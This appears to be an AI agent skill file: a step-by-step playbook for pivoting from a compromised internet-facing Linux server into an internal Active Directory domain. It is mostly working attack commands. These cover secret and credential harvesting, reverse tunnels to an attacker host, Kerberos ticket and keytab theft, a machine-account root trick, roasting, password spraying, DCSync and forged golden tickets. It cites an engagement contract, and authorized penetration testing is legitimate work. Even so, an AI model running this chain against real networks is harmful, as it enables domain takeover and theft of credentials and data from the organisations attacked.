---
name: external-to-internal-pivot
description: >
  External-to-internal pivot playbook for PNPT-style engagements: Linux
  webserver foothold → credential harvest → tunnel/pivot → internal Windows/AD
  compromise (Kerberos from Linux, keytab/ccache theft, Dollar Ticket, AD attack
  flow, CI/CD runner abuse, forest trust crossing). Load when a foothold on an
  internet-facing host is gained or an internal network becomes reachable.
---

# External → Internal Pivot (PNPT playbook)

The canonical PNPT chain: **external web app RCE → app/local secrets → DB dump →
offline crack → SSH to an AD-joined Linux host → harvest Kerberos artifacts →
pivot to Windows/AD → ACL abuse → DCSync → domain admin → trust crossing.**

## 1. From web RCE to first credentials (the first 10 minutes)

Harvest in this order — every one of these was a real solve:

1. **App config**: DB credentials, SMTP creds, API keys, JWT/HMAC secrets
   (`/proc/self/environ`, config files next to the app, dotenv, settings.py,
   appsettings.json, docker-compose remnants).
2. **DB dump** with the harvested creds: user tables → password hashes
   (note the hash format for hashcat `-m`).
3. **/proc**: environ of every service PID, cmdline, mounts (`cat /proc/*/environ`).
4. **History + keys**: `~/.bash_history`, `~/.ssh/*` (private keys, known_hosts
   = internal host map), `~/.mysql_history`.
5. **Cron + services**: /etc/crontab, systemd units — they run as OTHER users
   and name internal hosts.

## 2. Internal network discovery from the foothold

- `ip addr; ip route; cat /etc/resolv.conf` — the interface listing IS the
  internal subnet map. Multiple interfaces = router position.
- No nmap ping sweep through SOCKS (closed-vs-filtered is invisible) — use
  TCP-connect sweeps on the ports that matter:
  `for h in $(seq 1 254); do (timeout 1 bash -c "echo > /dev/tcp/10.0.0.$h/445") && echo $h; done`
  or nmap `-sT -Pn -p 445,88,389,5985 --open`.
- AD port fingerprints: **88 (Kerberos), 389/636 (LDAP), 445 (SMB), 5985 (WinRM),
  3268 (GC), 464 (kpasswd)**. DCs answer on most; member servers on 445/5985.
- DNS: `dig -x <ip>` reverse sweeps against the internal DNS often reveal
  hostnames/roles (dc01, git01, runner01).

## 3. Pivot tooling — decision tree

| Situation | Tool |
|---|---|
| SSH creds on the foothold | `ssh -D 1080` (SOCKS) or `sshuttle -r user@host <subnet>` (transparent) |
| Shell but no SSH (Linux→Linux) | **ligolo-ng** (TUN, best) or chisel reverse SOCKS |
| Only HTTP(S) egress allowed | chisel over HTTP (`chisel server -p 8080 --reverse` on attacker; client on foothold → `R:socks`) |
| Quick single port | socat / ssh -L |

```bash
# ligolo-ng (attacker side, as root):
ip tuntap add user $(whoami) mode tun ligolo; ip link set ligolo up
./proxy -selfcert
# (agent on foothold): ./agent -connect <attacker>:11601 -ignore-cert
ip route add 10.10.10.0/24 dev ligolo      # then route the internal subnet

# chisel (attacker): chisel server -p 8000 --reverse
# (foothold):        chisel client <attacker>:8000 R:socks
# then: proxychains4 nmap -sT -Pn -p 88,389,445,5985 <internal-range>
```

Run ALL internal tooling through proxychains4/SOCKS unless using ligolo TUN.

## 4. Linux host joined to AD — the artifact harvest

This is where domain access comes from:

- **`/etc/krb5.keytab`** — machine/service account Kerberos keys (≈ NT hash).
  `klist -k -t /etc/krb5.keytab`; extract with `ktutil` / `keytabutil`;
  use with impacket `-k -no-pass` or over-pass-the-hash.
- **ccache tickets**: `/tmp/krb5cc_*`, `$KRB5CCNAME` — copy and
  `export KRB5CCNAME=...` to impersonate that principal from Linux (impacket -k).
- **SSSD**: `/var/lib/sss/db/cache_<DOMAIN>.ldb` (cached hashes),
  `/var/lib/sss/secrets/secrets.ldb` (possible cleartext).
- **Samba/winbind**: `/var/lib/samba/private/secrets.tdb` (machine account password).
- `/etc/krb5.conf` — realm, KDC addresses, mapping rules.

## 5. Dollar Ticket — machine account becomes local root

MIT Kerberos `an2ln` mapping strips the trailing `$`: a machine account named
`root` maps to LOCAL user `root` on AD-joined hosts (SSSD/legacy, PAC checks off).

```
1. addcomputer.py -k DOMAIN/user:pass -computer-name root -computer-pass P@ss   # MachineAccountQuota>0
2. kinit root$ (or get TGT for the new machine principal)
3. ssh -o PreferredAuthentations=gssapi-with-mic -l root <target>               # local root
```

Check first: does SSH accept GSSAPI? (`ssh -o GSSAPIAuthentication=yes`); is
`pac_check` unset in sssd.conf? This is the "legacy Unix authentication
behavior" class — test it whenever a Linux host is domain-joined.

## 6. AD attack flow once you hold any domain credential

1. **BloodHound from Linux**: `bloodhound-python -d <dom> -u u -p p -dc <dc> -c All --zip`
   → shortest-path-to-DA queries.
2. **Kerberoasting**: `GetUserSPNs.py <dom>/u:p -dc-ip <dc> -request` → hashcat -m 13100.
3. **AS-REP roast**: `GetNPUsers.py <dom>/ -usersfile users.txt -no-pass` → hashcat -m 18200.
4. **Password spray** (careful: lockout policy): `nxc smb <dc> -u users.txt -p 'Season!2024' --continue-on-success`.
5. **ACL abuse** (from BloodHound): GenericAll/GenericWrite/WriteDACL/ForceChangePassword
   → targeted kerberoast, RBCD, add-to-group, grant DCSync.
6. **DCSync**: `secretsdump.py <dom>/user:pass@<dc>` → all hashes → golden ticket.
7. **Pass-the-hash/hash**: `nxc smb`, `evil-winrm -i <host> -u u -H <nt>`, psexec.py.

## 7. CI/CD pivot (Gitea/GitLab runners)

- Self-hosted Git with CI = code-exec-on-runner primitive: PR approval logic
  flaws (fork-context confusion, auto-approve on specific events), workflow
  injection via PR titles/branches, runner registration token reuse.
- The runner's identity (service account, keytab, agent token) is often MORE
  privileged than the repo account — harvest it from the runner host:
  home dir AND system locations (systemd unit env, /etc/systemd/system/*.service
  Environment= lines, config.toml for gitlab-runner, app.ini for Gitea).

## 8. Trust/forest crossing (two-forest setups)

- SID filtering modes: "Treat as External" blocks most SIDs but high-RID
  ranges may survive; know the RID structure (Domain Users 513, Admins 512,
  custom groups 1000+).
- Golden ticket with extra SIDs (sIDHistory) crafted to survive the filter;
  verify with `Rubeus /klist` or `whoami /all` on the target domain.

## 9. ARTEX-specific execution notes

- The worker image ships: chisel, proxychains4, socat, ssh, impacket (full),
  kinit/ktutil/kvno, bloodhound-python, certipy, netexec, evil-winrm, hashcat,
  john, rockyou. ligolo-ng + sshuttle + kerbrute are baked as of 2026-12-29.
- No inbound callbacks: bind relay/tunnel listeners on the WORKER and have the
  foothold connect OUT to the worker's container IP on the task network.
- Scope: internal subnets reached THROUGH an authorized foothold are in scope
  per the engagement contract; still record every internal host in facts.
